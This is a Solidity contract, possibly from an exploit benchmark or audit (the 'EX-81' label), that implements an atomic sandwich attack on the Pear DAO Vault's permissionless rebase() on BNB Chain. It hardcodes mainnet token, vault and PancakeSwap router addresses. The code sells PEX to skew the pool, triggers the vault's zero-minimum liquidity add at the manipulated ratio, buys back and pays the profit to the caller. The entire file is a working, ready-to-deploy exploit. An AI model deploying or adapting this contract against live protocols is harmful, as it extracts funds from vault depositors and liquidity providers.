// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IPancakeRouterV2 {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

interface IPearVault {
    function rebase() external;
}

/// @notice Atomic helper for EX-81 Pear DAO Vault.rebase() liquidity-add sandwich on BSC (chain id 56).
/// @dev The caller must approve this contract for `pexAmount` PEX first. The whole sell -> rebase -> buy-back
///      sequence executes in one transaction, so the intermediate manipulated state is never exposed.
///      It reverts atomically if the round trip is not profitable or if the Vault rebase does not add liquidity.
contract PearSandwich {
    address public constant PEX  = 0x6a0b66710567b6beb81A71F7e9466450a91a384b;
    address public constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address public constant VAULT = 0x263e0910C8c1B77B80CB9947B0FAC3735a6FEf4C;
    address public constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;

    event Executed(uint256 pexIn, uint256 wbnbIntermediate, uint256 pexOut, uint256 profitPex);

    function execute(uint256 pexAmount) external returns (uint256 profit) {
        require(pexAmount > 0, "PEX_AMOUNT_ZERO");
        require(
            IERC20(PEX).transferFrom(msg.sender, address(this), pexAmount),
            "PEX_TRANSFER_FROM"
        );
        require(IERC20(PEX).approve(ROUTER, pexAmount), "PEX_APPROVE");

        address[] memory pathSell = new address[](2);
        pathSell[0] = PEX;
        pathSell[1] = WBNB;
        uint256[] memory sellAmounts = IPancakeRouterV2(ROUTER).swapExactTokensForTokens(
            pexAmount,
            0,
            pathSell,
            address(this),
            block.timestamp
        );
        uint256 wbnbGot = sellAmounts[1];
        require(wbnbGot > 0, "NO_WBNB_OUT");
        require(IERC20(WBNB).approve(ROUTER, wbnbGot), "WBNB_APPROVE");

        // Permissionless, stale-timestamp, zero-minimum liquidity add at the manipulated pair ratio.
        IPearVault(VAULT).rebase();

        address[] memory pathBuy = new address[](2);
        pathBuy[0] = WBNB;
        pathBuy[1] = PEX;
        uint256[] memory buyAmounts = IPancakeRouterV2(ROUTER).swapExactTokensForTokens(
            wbnbGot,
            0,
            pathBuy,
            address(this),
            block.timestamp
        );
        uint256 pexOut = buyAmounts[1];
        require(pexOut > pexAmount, "NO_PROFIT");
        profit = pexOut - pexAmount;
        require(IERC20(PEX).transfer(msg.sender, pexOut), "PEX_TRANSFER_OUT");
        emit Executed(pexAmount, wbnbGot, pexOut, profit);
    }
}
